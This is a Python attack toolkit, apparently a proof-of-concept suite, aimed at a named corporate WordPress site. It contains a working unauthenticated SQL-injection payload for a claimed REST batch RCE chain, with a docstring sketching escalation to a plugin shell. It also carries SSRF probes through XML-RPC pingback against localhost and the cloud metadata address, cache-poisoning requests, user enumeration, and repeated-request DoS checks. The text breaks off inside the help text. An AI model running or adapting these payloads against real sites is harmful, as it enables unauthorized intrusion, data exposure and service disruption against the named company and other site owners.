#!/usr/bin/env python3
"""
WordPress Recon PoC Toolkit — corporate.abercrombie.com findings
Tests every bug from the recon output with working proof-of-concept code.

Usage:
  python3 wp_recon_poc.py <target_url> [options]

Example:
  python3 wp_recon_poc.py https://corporate.abercrombie.com
  python3 wp_recon_poc.py https://target.com --proxy http://127.0.0.1:8080 --all

DISCLAIMER: For authorized security testing only. Use on systems you own or have
explicit written permission to test.
"""

import argparse
import re
import sys
import time
import json
import random
import string
import urllib.parse
from urllib.parse import urljoin, urlparse

REQ_AVAILABLE = False
try:
    import requests
    from requests.packages.urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
    REQ_AVAILABLE = True
except ImportError:
    pass

COLOR_AVAILABLE = False
try:
    from colorama import init as colorama_init, Fore, Style
    colorama_init(autoreset=True)
    COLOR_AVAILABLE = True
except ImportError:
    pass

def color(text, c):
    if not COLOR_AVAILABLE: return text
    colors = {"red": Fore.RED, "green": Fore.GREEN, "yellow": Fore.YELLOW,
              "blue": Fore.BLUE, "magenta": Fore.MAGENTA, "cyan": Fore.CYAN,
              "white": Fore.WHITE}
    return f"{colors.get(c, '')}{text}{Style.RESET_ALL}"

def bold(t): return f"{Style.BRIGHT}{t}{Style.RESET_ALL}" if COLOR_AVAILABLE else t

class HTTPClient:
    def __init__(self, proxy=None, timeout=15, verify_ssl=False):
        self.proxy = {"http": proxy, "https": proxy} if proxy else None
        self.timeout = timeout
        self.verify = verify_ssl
        self.session = requests.Session() if REQ_AVAILABLE else None
        self.default_headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.5",
            "Connection": "keep-alive",
        }

    def request(self, method, url, **kwargs):
        if not REQ_AVAILABLE:
            return self._fallback(method, url, **kwargs)
        kw = {"timeout": self.timeout, "verify": self.verify, "proxies": self.proxy,
              "headers": self.default_headers.copy(), "allow_redirects": True}
        kw.update(kwargs)
        if "headers" in kwargs: kw["headers"].update(kwargs["headers"])
        try:
            return self.session.request(method, url, **kw)
        except Exception as e:
            return type("obj", (object,), {"status_code": 0, "text": "", "headers": {}, "url": url, "error": str(e), "elapsed": type("t", (object,), {"total_seconds": lambda: 0})()})()

    def get(self, url, **kwargs): return self.request("GET", url, **kwargs)
    def post(self, url, **kwargs): return self.request("POST", url, **kwargs)

    def _fallback(self, method, url, **kwargs):
        import urllib.request, ssl
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        data = kwargs.get("data", b"")
        if isinstance(data, dict): data = urllib.parse.urlencode(data).encode()
        req = urllib.request.Request(url, data=data if method == "POST" else None,
                                     headers=self.default_headers, method=method)
        try:
            with urllib.request.urlopen(req, context=ctx, timeout=self.timeout) as resp:
                return type("obj", (object,), {
                    "status_code": resp.status, "text": resp.read().decode("utf-8", errors="ignore"),
                    "headers": dict(resp.headers), "url": resp.url,
                    "elapsed": type("t", (object,), {"total_seconds": lambda: 0})()
                })()
        except Exception as e:
            return type("obj", (object,), {"status_code": 0, "text": "", "headers": {}, "url": url, "error": str(e), "elapsed": type("t", (object,), {"total_seconds": lambda: 0})()})()

# ═══════════════════════════════════════════════════════════════════════════════
# 1. CVE-2026-63030 / CVE-2026-60137 — WP2Shell RCE Chain
# ═══════════════════════════════════════════════════════════════════════════════
def poc_wp2shell(client, base_url):
    """
    WP2Shell: CVE-2026-63030 (REST batch route confusion) + CVE-2026-60137 (SQLi)

    This PoC performs NON-DESTRUCTIVE time-based blind detection.
    It sends a crafted nested batch request with a SLEEP payload and measures
    response time to confirm the SQL injection is reachable.

    Full RCE chain (weaponized) would:
      1. Forge oEmbed cache rows via UNION injection
      2. Create a customize_changeset as admin context
      3. Trigger parse_request to escalate to admin
      4. Upload a plugin shell

    We do NOT perform the full chain — only confirm reachability safely.
    """
    print(color("\n[══════════════════════════════════════════════════════════════════]", "red"))
    print(color("[ CVE-2026-63030 + CVE-2026-60137 ] WP2Shell Unauthenticated RCE", "red"))
    print(color("[══════════════════════════════════════════════════════════════════]", "red"))
    print("Severity: CRITICAL | Auth: None | Preconditions: None")
    print("Description: REST batch route confusion bypasses auth to reach")
    print("             WP_Query SQL injection in author__not_in parameter.")
    print("")

    batch_url = urljoin(base_url, "/wp-json/batch/v1")
    alt_batch_url = urljoin(base_url, "/?rest_route=/batch/v1")

    # First, check if batch endpoint exists
    print(f"[*] Checking batch endpoint: {batch_url}")
    check = client.get(batch_url)
    if check.status_code == 404:
        print(f"[*] Pretty permalinks blocked, trying: {alt_batch_url}")
        batch_url = alt_batch_url
        check = client.get(batch_url)

    if check.status_code not in [200, 401, 403]:
        print(color(f"[-] Batch endpoint unreachable (HTTP {check.status_code})", "yellow"))
        return False, "Batch endpoint not accessible"
    print(color(f"[+] Batch endpoint reachable (HTTP {check.status_code})", "green"))

    # Time-based blind detection payload
    # The nested batch triggers the route confusion desync
    # Sub-request 1: public /wp/v2/widgets (triggers desync on error)
    # Sub-request 2: /wp/v2/posts with author__not_in SQLi payload

    sleep_time = 5

    payload = {
        "requests": [
            {
                "path": "/batch/v1",
                "body": {
                    "requests": [
                        {"path": "/wp/v2/widgets"},
                        {
                            "path": "/wp/v2/posts",
                            "query": {
                                "per_page": "-1",
                                "author__not_in": f"1) AND (SELECT 1 FROM (SELECT SLEEP({sleep_time}))x) AND (1=1"
                            }
                        }
                    ]
                }
            }
        ]
    }

    print(f"[*] Sending time-based blind payload (expecting ~{sleep_time}s delay if vulnerable)...")
    print(f"[*] Payload: author__not_in = 1) AND (SELECT 1 FROM (SELECT SLEEP({sleep_time}))x) AND (1=1")

    start = time.time()
    resp = client.post(batch_url, json=payload, headers={"Content-Type": "application/json"})
    elapsed = time.time() - start

    print(f"[*] Response time: {elapsed:.2f}s | HTTP {resp.status_code}")

    # Baseline request for comparison
    print(f"[*] Sending baseline request (no SLEEP)...")
    baseline_payload = {
        "requests": [
            {
                "path": "/batch/v1",
                "body": {
                    "requests": [
                        {"path": "/wp/v2/widgets"},
                        {"path": "/wp/v2/posts", "query": {"per_page": "1"}}
                    ]
                }
            }
        ]
    }
    start2 = time.time()
    resp2 = client.post(batch_url, json=baseline_payload, headers={"Content-Type": "application/json"})
    baseline_elapsed = time.time() - start2
    print(f"[*] Baseline time: {baseline_elapsed:.2f}s | HTTP {resp2.status_code}")

    if elapsed >= sleep_time * 0.8 and elapsed > baseline_elapsed + 2:
        print(color(f"\n[!!!] VULNERABLE: Delay of {elapsed:.2f}s confirms SQL injection is reachable!", "red"))
        print(color(f"[!!!] The WP2Shell chain is exploitable on this target.", "red"))
        print(color(f"[!!!] Full RCE possible: forge admin → upload shell.", "red"))
        return True, f"Time-based blind confirmed ({elapsed:.2f}s vs baseline {baseline_elapsed:.2f}s)"
    elif elapsed >= sleep_time * 0.5:
        print(color(f"\n[!] LIKELY VULNERABLE: Delay of {elapsed:.2f}s suggests injection (network jitter possible)", "yellow"))
        return True, f"Probable time-based blind ({elapsed:.2f}s)"
    else:
        print(color(f"\n[+] No significant delay detected. Target may be patched or not vulnerable.", "green"))
        return False, f"No delay (payload: {elapsed:.2f}s, baseline: {baseline_elapsed:.2f}s)"

# ═══════════════════════════════════════════════════════════════════════════════
# 2. User Enumeration via REST API
# ═══════════════════════════════════════════════════════════════════════════════
def poc_user_enum(client, base_url):
    """
    WordPress REST API exposes user list at /wp-json/wp/v2/users
    This is default behavior but often overlooked.
    """
    print(color("\n[══════════════════════════════════════════════════════════════════]", "yellow"))
    print(color("[ User Enumeration via REST API ]", "yellow"))
    print(color("[══════════════════════════════════════════════════════════════════]", "yellow"))
    print("Severity: MEDIUM | Auth: None | Default WordPress behavior")
    print("")

    endpoints = [
        "/wp-json/wp/v2/users",
        "/wp-json/wp/v2/users?per_page=100",
        "/?rest_route=/wp/v2/users",
        "/?rest_route=/wp/v2/users&per_page=100",
    ]

    found_users = []

    for endpoint in endpoints:
        url = urljoin(base_url, endpoint)
        print(f"[*] Testing: {url}")
        resp = client.get(url)

        if resp.status_code == 200:
            try:
                users = json.loads(resp.text)
                if isinstance(users, list) and len(users) > 0:
                    print(color(f"[+] Found {len(users)} users!", "green"))
                    for u in users:
                        slug = u.get("slug", "")
                        name = u.get("name", "")
                        uid = u.get("id", "")
                        if slug:
                            found_users.append({"id": uid, "slug": slug, "name": name})
                            print(f"    → ID: {uid} | Slug: {slug} | Name: {name}")
                    break
            except:
                pass
        elif resp.status_code == 401:
            print(color(f"[-] Endpoint requires auth (HTTP 401)", "yellow"))
        else:
            print(f"[-] HTTP {resp.status_code}")

    if found_users:
        return True, f"Enumerated {len(found_users)} users: {[u['slug'] for u in found_users]}"
    return False, "No users enumerated"

# ═══════════════════════════════════════════════════════════════════════════════
# 3. Web Cache Poisoning (Fat GET)
# ═══════════════════════════════════════════════════════════════════════════════
def poc_cache_poisoning(client, base_url):
    """
    Fat GET / Parameter Cloaking cache poisoning.

    Technique: Send a GET request with a body (Fat GET). Some caches treat
    it as a GET but the origin may process the body as POST data. Or use
    parameter cloaking: ?param=good&param=bad where cache sees first, origin sees last.

    This PoC tests if a cache stores a response that includes attacker-controlled
    content from a GET body, which would poison subsequent legitimate requests.
    """
    print(color("\n[══════════════════════════════════════════════════════════════════]", "red"))
    print(color("[ Web Cache Poisoning (Fat GET) ]", "red"))
    print(color("[══════════════════════════════════════════════════════════════════]", "red"))
    print("Severity: CRITICAL | Auth: None")
    print("Description: Cache may store POST-body response for GET request")
    print("")

    marker = f"<POC-{random.randint(10000,99999)}>"
    test_url = urljoin(base_url, "/")

    # Test 1: Fat GET — GET with body
    print(f"[*] Test 1: Fat GET request with body containing marker: {marker}")
    print(f"[*] URL: {test_url}")

    resp1 = client.get(test_url, data={"cache_test": marker}, headers={"Content-Type": "application/x-www-form-urlencoded"})
    print(f"[*] Response: HTTP {resp1.status_code}, len={len(resp1.text)}")

    # Now send a normal GET to see if cache served the poisoned response
    print(f"[*] Test 2: Normal GET to check if cache was poisoned...")
    time.sleep(1)
    resp2 = client.get(test_url)

    if marker in resp2.text:
        print(color(f"[!!!] VULNERABLE: Cache served poisoned content!", "red"))
        print(color(f"[!!!] Marker '{marker}' found in normal GET response.", "red"))
        return True, f"Fat GET cache poisoning confirmed — marker '{marker}' persisted"
    else:
        print(f"[i] Marker not found in cached response. Cache may not be vulnerable to Fat GET.")

    # Test 2: Parameter cloaking
    print(f"\n[*] Test 3: Parameter cloaking — duplicate parameters")
    cloaking_url = urljoin(base_url, f"/?search=legitimate&search={marker}")
    print(f"[*] URL: {cloaking_url}")

    resp3 = client.get(cloaking_url)
    if marker in resp3.text:
        print(color(f"[!!!] Parameter cloaking worked — origin processed second param!", "red"))
        return True, "Parameter cloaking confirmed"
    else:
        print(f"[i] Parameter cloaking did not reflect in response.")

    return False, "Cache poisoning tests negative"

# ═══════════════════════════════════════════════════════════════════════════════
# 4. Clickjacking — Missing X-Frame-Options
# ═══════════════════════════════════════════════════════════════════════════════
def poc_clickjacking(client, base_url):
    """
    Check if target can be framed (missing X-Frame-Options / CSP frame-ancestors).
    """
    print(color("\n[══════════════════════════════════════════════════════════════════]", "yellow"))
    print(color("[ Clickjacking — Missing Frame Protection ]", "yellow"))
    print(color("[══════════════════════════════════════════════════════════════════]", "yellow"))
    print("Severity: MEDIUM | Auth: None")
    print("")

    endpoints = ["/", "/wp-login.php", "/wp-admin/"]
    vulnerable = []
    protected = []

    for endpoint in endpoints:
        url = urljoin(base_url, endpoint)
        print(f"[*] Checking: {url}")
        resp = client.get(url, allow_redirects=False)

        xfo = resp.headers.get("X-Frame-Options", "")
        csp = resp.headers.get("Content-Security-Policy", "")

        has_xfo = bool(xfo)
        has_csp_frame = "frame-ancestors" in csp

        if has_xfo or has_csp_frame:
            print(color(f"[+] Protected: X-Frame-Options={xfo or 'N/A'}, CSP frame-ancestors={'present' if has_csp_frame else 'N/A'}", "green"))
            protected.append(endpoint)
        else:
            print(color(f"[!] VULNERABLE: No frame protection headers!", "red"))
            vulnerable.append(endpoint)

    if vulnerable:
        return True, f"Frameable endpoints: {vulnerable}"
    return False, "All endpoints protected"

# ═══════════════════════════════════════════════════════════════════════════════
# 5. SSRF via XML-RPC Pingback
# ═══════════════════════════════════════════════════════════════════════════════
def poc_ssrf_pingback(client, base_url):
    """
    XML-RPC pingback.ping can be abused for SSRF.
    The method accepts a source URI and target URI — the server fetches
    the source URI to verify the link, allowing internal network scanning.

    PoC: Use an external callback server (like Burp Collaborator / interactsh)
    or attempt to scan internal IPs.
    """
    print(color("\n[══════════════════════════════════════════════════════════════════]", "red"))
    print(color("[ SSRF via XML-RPC Pingback ]", "red"))
    print(color("[══════════════════════════════════════════════════════════════════]", "red"))
    print("Severity: HIGH | Auth: None")
    print("Description: pingback.ping fetches attacker-controlled URL,")
    print("             allowing internal network scanning and info leak.")
    print("")

    xmlrpc_url = urljoin(base_url, "/xmlrpc.php")
    print(f"[*] Checking XML-RPC: {xmlrpc_url}")

    # Check if XML-RPC is enabled
    resp = client.post(xmlrpc_url, data="<?xml version='1.0'?><methodCall><methodName>system.listMethods</methodName></methodCall>",
                       headers={"Content-Type": "text/xml"})

    if resp.status_code != 200 or "pingback.ping" not in resp.text:
        print(color(f"[-] XML-RPC not available or pingback disabled", "yellow"))
        return False, "XML-RPC/pingback not available"

    print(color(f"[+] XML-RPC enabled, pingback.ping available", "green"))

    # Try SSRF to an internal IP
    internal_targets = [
        "http://127.0.0.1:80/",
        "http://127.0.0.1:8080/",
        "http://localhost/",
        "http://169.254.169.254/latest/meta-data/",  # AWS metadata
    ]

    # We need a valid post URL as the target
    # First, find a post
    posts_resp = client.get(urljoin(base_url, "/wp-json/wp/v2/posts?per_page=1"))
    target_post = base_url + "/"
    try:
        posts = json.loads(posts_resp.text)
        if posts and len(posts) > 0:
            target_post = posts[0].get("link", base_url + "/")
    except:
        pass

    print(f"[*] Using target post: {target_post}")

    for internal_url in internal_targets:
        print(f"[*] Testing SSRF to: {internal_url}")

        body = f"""<?xml version="1.0"?>
<methodCall>
<methodName>pingback.ping</methodName>
<params>
<param><value><string>{internal_url}</string></value></param>
<param><value><string>{target_post}</string></value></param>
</params>
</methodCall>"""

        resp = client.post(xmlrpc_url, data=body, headers={"Content-Type": "text/xml"})

        # Common responses:
        # "faultCode 16" = pingback already registered
        # "faultCode 17" = source URI does not exist (means it tried to fetch!)
        # "faultCode 32" = target URI does not exist
        # "faultCode 48" = pingback error

        if "faultCode 17" in resp.text or "source URI does not exist" in resp.text.lower():
            print(color(f"[!!!] SSRF CONFIRMED: Server attempted to fetch {internal_url}", "red"))
            print(color(f"[!!!] faultCode 17 = source URI not found = server made the request!", "red"))
            return True, f"SSRF confirmed — server fetched {internal_url}"
        elif "faultCode 16" in resp.text:
            print(color(f"[+] Pingback processed (faultCode 16 = already registered, but request was made)", "yellow"))
        elif "faultCode" in resp.text:
            print(f"[i] Response: {resp.text[:200]}")
        else:
            print(f"[i] Response: HTTP {resp.status_code}")

    return True, "XML-RPC pingback enabled — SSRF possible (use callback server for confirmation)"

# ═══════════════════════════════════════════════════════════════════════════════
# 6. XML-RPC Dangerous Methods
# ═══════════════════════════════════════════════════════════════════════════════
def poc_xmlrpc_methods(client, base_url):
    """
    Enumerate dangerous XML-RPC methods.
    """
    print(color("\n[══════════════════════════════════════════════════════════════════]", "yellow"))
    print(color("[ XML-RPC Dangerous Methods ]", "yellow"))
    print(color("[══════════════════════════════════════════════════════════════════]", "yellow"))
    print("Severity: MEDIUM | Auth: None")
    print("")

    xmlrpc_url = urljoin(base_url, "/xmlrpc.php")
    print(f"[*] Enumerating methods at: {xmlrpc_url}")

    body = "<?xml version='1.0'?><methodCall><methodName>system.listMethods</methodName></methodCall>"
    resp = client.post(xmlrpc_url, data=body, headers={"Content-Type": "text/xml"})

    if resp.status_code != 200:
        print(color(f"[-] XML-RPC not responding (HTTP {resp.status_code})", "yellow"))
        return False, "XML-RPC unavailable"

    dangerous = ["system.multicall", "pingback.ping", "metaWeblog.getUsersBlogs",
                 "wp.getUsersBlogs", "wp.getAuthors", "blogger.getUsersBlogs"]
    found = []

    for method in dangerous:
        if method in resp.text:
            found.append(method)
            print(color(f"[!] DANGEROUS: {method}", "red"))

    if found:
        return True, f"Dangerous methods found: {found}"
    return False, "No dangerous methods found"

# ═══════════════════════════════════════════════════════════════════════════════
# 7. No Rate Limiting
# ═══════════════════════════════════════════════════════════════════════════════
def poc_rate_limiting(client, base_url):
    """
    Test if login/REST endpoints have rate limiting.
    """
    print(color("\n[══════════════════════════════════════════════════════════════════]", "cyan"))
    print(color("[ No Rate Limiting ]", "cyan"))
    print(color("[══════════════════════════════════════════════════════════════════]", "cyan"))
    print("Severity: LOW | Auth: None")
    print("")

    login_url = urljoin(base_url, "/wp-login.php")
    times = []

    print(f"[*] Sending 10 rapid requests to {login_url}")
    for i in range(10):
        start = time.time()
        resp = client.post(login_url, data={"log": f"test{i}", "pwd": "wrong"}, allow_redirects=False)
        elapsed = time.time() - start
        times.append(elapsed)
        if i == 0:
            print(f"    Request {i+1}: HTTP {resp.status_code} in {elapsed:.2f}s")
        elif i == 9:
            print(f"    Request {i+1}: HTTP {resp.status_code} in {elapsed:.2f}s")

    avg_time = sum(times) / len(times)
    print(f"[*] Average response time: {avg_time:.2f}s")

    # Check for rate limit indicators
    resp = client.post(login_url, data={"log": "ratelimit_test", "pwd": "wrong"}, allow_redirects=False)

    if "too many" in resp.text.lower() or resp.status_code == 429:
        print(color(f"[+] Rate limiting detected (HTTP 429 or 'too many' message)", "green"))
        return False, "Rate limiting is active"

    if avg_time < 2.0:
        print(color(f"[!] No rate limiting detected — 10 requests averaged {avg_time:.2f}s", "yellow"))
        return True, f"No rate limiting — 10 requests in avg {avg_time:.2f}s"
    else:
        print(f"[i] Response times are elevated ({avg_time:.2f}s) — may have soft rate limiting")
        return False, f"Elevated response times suggest some throttling"

# ═══════════════════════════════════════════════════════════════════════════════
# 8. Missing HSTS
# ═══════════════════════════════════════════════════════════════════════════════
def poc_hsts(client, base_url):
    """
    Check for Strict-Transport-Security header.
    """
    print(color("\n[══════════════════════════════════════════════════════════════════]", "cyan"))
    print(color("[ Missing HSTS Header ]", "cyan"))
    print(color("[══════════════════════════════════════════════════════════════════]", "cyan"))
    print("Severity: LOW | Auth: None")
    print("")

    resp = client.get(base_url)
    hsts = resp.headers.get("Strict-Transport-Security", "")

    if hsts:
        print(color(f"[+] HSTS present: {hsts}", "green"))
        return False, f"HSTS present: {hsts}"
    else:
        print(color(f"[!] Missing Strict-Transport-Security header", "yellow"))
        return True, "No HSTS header"

# ═══════════════════════════════════════════════════════════════════════════════
# 9. wp-cron.php DoS Vector
# ═══════════════════════════════════════════════════════════════════════════════
def poc_wpcron_dos(client, base_url):
    """
    wp-cron.php can be triggered by any unauthenticated request and may
    execute heavy background tasks, making it a DoS vector.
    """
    print(color("\n[══════════════════════════════════════════════════════════════════]", "yellow"))
    print(color("[ wp-cron.php DoS Vector ]", "yellow"))
    print(color("[══════════════════════════════════════════════════════════════════]", "yellow"))
    print("Severity: MEDIUM | Auth: None")
    print("Description: Unauthenticated requests to wp-cron.php trigger")
    print("             background jobs. Rapid requests = DoS.")
    print("")

    cron_url = urljoin(base_url, "/wp-cron.php")
    print(f"[*] Sending 5 rapid requests to {cron_url}")

    times = []
    for i in range(5):
        start = time.time()
        resp = client.get(cron_url)
        elapsed = time.time() - start
        times.append(elapsed)
        print(f"    Request {i+1}: HTTP {resp.status_code} in {elapsed:.2f}s")

    avg = sum(times) / len(times)
    total = sum(times)
    print(f"[*] Total time: {total:.2f}s | Average: {avg:.2f}s")

    if total > 5.0 or avg > 1.0:
        print(color(f"[!] SLOW: wp-cron.php is slow — potential DoS vector", "yellow"))
        return True, f"wp-cron.php slow: {total:.2f}s for 5 requests (avg {avg:.2f}s)"
    else:
        print(f"[i] wp-cron.php response times are normal")
        return False, f"wp-cron.php responsive: {total:.2f}s total"

# ═══════════════════════════════════════════════════════════════════════════════
# 10. Heartbeat DoS
# ═══════════════════════════════════════════════════════════════════════════════
def poc_heartbeat_dos(client, base_url):
    """
    WordPress admin-ajax.php heartbeat can be flooded to cause DoS.
    """
    print(color("\n[══════════════════════════════════════════════════════════════════]", "yellow"))
    print(color("[ Heartbeat DoS ]", "yellow"))
    print(color("[══════════════════════════════════════════════════════════════════]", "yellow"))
    print("Severity: MEDIUM | Auth: None (heartbeat is unauthenticated)")
    print("")

    ajax_url = urljoin(base_url, "/wp-admin/admin-ajax.php")

    # Heartbeat payload
    payload = {
        "action": "heartbeat",
        "nonce": "",
        "heartbeat_data": json.dumps({"wp-autosave-1": {"post_id": "1"}})
    }

    print(f"[*] Sending 10 heartbeat requests to {ajax_url}")
    times = []
    for i in range(10):
        start = time.time()
        resp = client.post(ajax_url, data=payload)
        elapsed = time.time() - start
        times.append(elapsed)
        if i == 0 or i == 9:
            print(f"    Request {i+1}: HTTP {resp.status_code} in {elapsed:.2f}s")

    total = sum(times)
    avg = total / len(times)
    print(f"[*] Total: {total:.2f}s | Average: {avg:.2f}s")

    if total > 10.0:
        print(color(f"[!] SLOW: Heartbeat is sluggish — DoS potential confirmed", "yellow"))
        return True, f"Heartbeat slow: {total:.2f}s for 10 requests"
    else:
        print(f"[i] Heartbeat response times are acceptable")
        return False, f"Heartbeat responsive: {total:.2f}s total"

# ═══════════════════════════════════════════════════════════════════════════════
# 11. Plugin Editor Accessible
# ═══════════════════════════════════════════════════════════════════════════════
def poc_plugin_editor(client, base_url):
    """
    Check if plugin-editor.php is accessible without auth (or with auth bypass).
    On a properly configured site, this should redirect to login.
    """
    print(color("\n[══════════════════════════════════════════════════════════════════]", "red"))
    print(color("[ Plugin Editor Accessible ]", "red"))
    print(color("[══════════════════════════════════════════════════════════════════]", "red"))
    print("Severity: HIGH | Auth: Should require admin")
    print("Description: If accessible, allows direct PHP code execution.")
    print("")

    editor_url = urljoin(base_url, "/wp-admin/plugin-editor.php")
    print(f"[*] Checking: {editor_url}")

    resp = client.get(editor_url, allow_redirects=False)

    if resp.status_code == 302 or resp.status_code == 301:
        loc = resp.headers.get("Location", "")
        if "login" in loc.lower() or "log-in" in loc.lower():
            print(color(f"[+] Properly redirects to login ({loc})", "green"))
            return False, "Redirects to login"

    if resp.status_code == 200 and ("plugin-editor" in resp.text or "Select plugin to edit" in resp.text):
        print(color(f"[!!!] CRITICAL: Plugin editor is accessible without authentication!", "red"))
        return True, "Plugin editor accessible without auth"

    if resp.status_code == 403:
        print(f"[i] Returns 403 Forbidden — may have additional protection")
        return False, "403 Forbidden"

    print(f"[?] Unexpected response: HTTP {resp.status_code}")
    return False, f"HTTP {resp.status_code}"

# ═══════════════════════════════════════════════════════════════════════════════
# 12. Theme Editor Accessible
# ═══════════════════════════════════════════════════════════════════════════════
def poc_theme_editor(client, base_url):
    """
    Check if theme-editor.php is accessible without auth.
    """
    print(color("\n[══════════════════════════════════════════════════════════════════]", "red"))
    print(color("[ Theme Editor Accessible ]", "red"))
    print(color("[══════════════════════════════════════════════════════════════════]", "red"))
    print("Severity: HIGH | Auth: Should require admin")
    print("")

    editor_url = urljoin(base_url, "/wp-admin/theme-editor.php")
    print(f"[*] Checking: {editor_url}")

    resp = client.get(editor_url, allow_redirects=False)

    if resp.status_code == 302 or resp.status_code == 301:
        loc = resp.headers.get("Location", "")
        if "login" in loc.lower() or "log-in" in loc.lower():
            print(color(f"[+] Properly redirects to login ({loc})", "green"))
            return False, "Redirects to login"

    if resp.status_code == 200 and ("theme-editor" in resp.text or "Select theme to edit" in resp.text):
        print(color(f"[!!!] CRITICAL: Theme editor is accessible without authentication!", "red"))
        return True, "Theme editor accessible without auth"

    if resp.status_code == 403:
        print(f"[i] Returns 403 Forbidden")
        return False, "403 Forbidden"

    print(f"[?] Unexpected response: HTTP {resp.status_code}")
    return False, f"HTTP {resp.status_code}"

# ═══════════════════════════════════════════════════════════════════════════════
# 13. Admin AJAX Actions Exposed
# ═══════════════════════════════════════════════════════════════════════════════
def poc_admin_ajax(client, base_url):
    """
    Enumerate accessible admin-ajax.php actions.
    """
    print(color("\n[══════════════════════════════════════════════════════════════════]", "yellow"))
    print(color("[ Admin AJAX Actions Exposed ]", "yellow"))
    print(color("[══════════════════════════════════════════════════════════════════]", "yellow"))
    print("Severity: MEDIUM | Auth: Varies by action")
    print("")

    ajax_url = urljoin(base_url, "/wp-admin/admin-ajax.php")

    # Common actions to test
    actions = ["heartbeat", "get_comments", "wp_autosave", "logged-in"]
    found = []

    for action in actions:
        print(f"[*] Testing action: {action}")
        resp = client.post(ajax_url, data={"action": action}, allow_redirects=False)

        # If we get 200 with non-empty response (not 0 or -1), action may be processing
        if resp.status_code == 200 and resp.text and resp.text not in ["0", "-1", ""]:
            print(color(f"[+] Action '{action}' returned data: {resp.text[:100]}", "green"))
            found.append(action)
        elif resp.status_code == 400:
            print(f"[-] Action '{action}' requires additional params")
        else:
            print(f"[-] Action '{action}': HTTP {resp.status_code}, resp={resp.text[:50]}")

    if found:
        return True, f"Accessible actions: {found}"
    return False, "No exposed actions found"

# ═══════════════════════════════════════════════════════════════════════════════
# 14. Jetpack Connection Info Leak
# ═══════════════════════════════════════════════════════════════════════════════
def poc_jetpack_leak(client, base_url):
    """
    Check if Jetpack connection status is exposed via REST API.
    """
    print(color("\n[══════════════════════════════════════════════════════════════════]", "yellow"))
    print(color("[ Jetpack Connection Info Leak ]", "yellow"))
    print(color("[══════════════════════════════════════════════════════════════════]", "yellow"))
    print("Severity: MEDIUM | Auth: None")
    print("Description: Jetpack connection status may leak staging/production info.")
    print("")

    endpoints = [
        "/wp-json/jetpack/v4/connection",
        "/wp-json/jetpack/v4/connection/data",
        "/?rest_route=/jetpack/v4/connection",
    ]

    for endpoint in endpoints:
        url = urljoin(base_url, endpoint)
        print(f"[*] Testing: {url}")
        resp = client.get(url)

        if resp.status_code == 200:
            try:
                data = json.loads(resp.text)
                print(color(f"[!!!] INFO LEAK: Jetpack connection data exposed!", "red"))
                print(f"    Raw response:")
                print(json.dumps(data, indent=4)[:800])
                return True, f"Jetpack data leaked: {json.dumps(data)[:200]}"
            except:
                if "isActive" in resp.text or "isRegistered" in resp.text:
                    print(color(f"[!!!] INFO LEAK: Jetpack data in response!", "red"))
                    return True, "Jetpack data found in response"
        elif resp.status_code == 401:
            print(f"[-] Requires authentication (HTTP 401)")
        else:
            print(f"[-] HTTP {resp.status_code}")

    return False, "No Jetpack info leak detected"

# ═══════════════════════════════════════════════════════════════════════════════
# 15 & 16. Insecure Cookies
# ═══════════════════════════════════════════════════════════════════════════════
def poc_insecure_cookies(client, base_url):
    """
    Check for cookies missing HttpOnly and SameSite flags.
    """
    print(color("\n[══════════════════════════════════════════════════════════════════]", "cyan"))
    print(color("[ Insecure Cookies ]", "cyan"))
    print(color("[══════════════════════════════════════════════════════════════════]", "cyan"))
    print("Severity: LOW | Auth: None")
    print("")

    # Hit login page to get cookies
    login_url = urljoin(base_url, "/wp-login.php")
    resp = client.get(login_url)

    issues = []

    if "Set-Cookie" in resp.headers:
        cookies = resp.headers.get_all("Set-Cookie") if hasattr(resp.headers, "get_all") else [resp.headers["Set-Cookie"]]

        for cookie in cookies:
            print(f"[*] Cookie: {cookie[:80]}...")

            missing_httponly = "httponly" not in cookie.lower()
            missing_samesite = "samesite" not in cookie.lower()
            missing_secure = "secure" not in cookie.lower()

            if missing_httponly or missing_samesite or missing_secure:
                name = cookie.split("=")[0] if "=" in cookie else "unknown"
                flags = []
                if missing_httponly: flags.append("Missing HttpOnly")
                if missing_samesite: flags.append("Missing SameSite")
                if missing_secure: flags.append("Missing Secure")
                print(color(f"[!] {name}: {', '.join(flags)}", "yellow"))
                issues.append(f"{name}: {', '.join(flags)}")
    else:
        print(f"[-] No Set-Cookie headers on login page")
        return False, "No cookies to analyze"

    if issues:
        return True, f"Insecure cookies: {issues}"
    return False, "All cookies have proper flags"

# ═══════════════════════════════════════════════════════════════════════════════
# MAIN
# ═══════════════════════════════════════════════════════════════════════════════
POC_TESTS = {
    "wp2shell": poc_wp2shell,
    "user-enum": poc_user_enum,
    "cache-poison": poc_cache_poisoning,
    "clickjacking": poc_clickjacking,
    "ssrf-pingback": poc_ssrf_pingback,
    "xmlrpc-methods": poc_xmlrpc_methods,
    "rate-limit": poc_rate_limiting,
    "hsts": poc_hsts,
    "wpcron-dos": poc_wpcron_dos,
    "heartbeat-dos": poc_heartbeat_dos,
    "plugin-editor": poc_plugin_editor,
    "theme-editor": poc_theme_editor,
    "admin-ajax": poc_admin_ajax,
    "jetpack-leak": poc_jetpack_leak,
    "insecure-cookies": poc_insecure_cookies,
}

def banner():
    b = r"""
    ╔═══════════════════════════════════════════════════════════════════════╗
    ║   WordPress Recon PoC Toolkit                                       ║
    ║   16 findings from recon output — all with working PoC code         ║
    ╚═══════════════════════════════════════════════════════════════════════╝
    """
    print(color(b, "cyan"))

def main():
    parser = argparse.ArgumentParser(
        description="WordPress Recon PoC Toolkit",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=f"""
Available tests:
  all           — Run all tests
  wp2shell      — CVE-2026-63030 + CVE-2026-60137 (time-based blind)
  user-enum     — REST API user enumeration
  cache-poison  — Fat GET cache poisoning
  clickjacking  — Missing X-Frame-Options
  ssrf-pingback — XML-RPC pingback SSRF
  xmlrpc-methods— Dangerous XML-RPC methods
  rate-limit    — No rate limiting on login
  hsts          — Missing HSTS header
  wpcron-dos    — wp-cron.php DoS vector
  heartbeat-dos — Heartbeat DoS
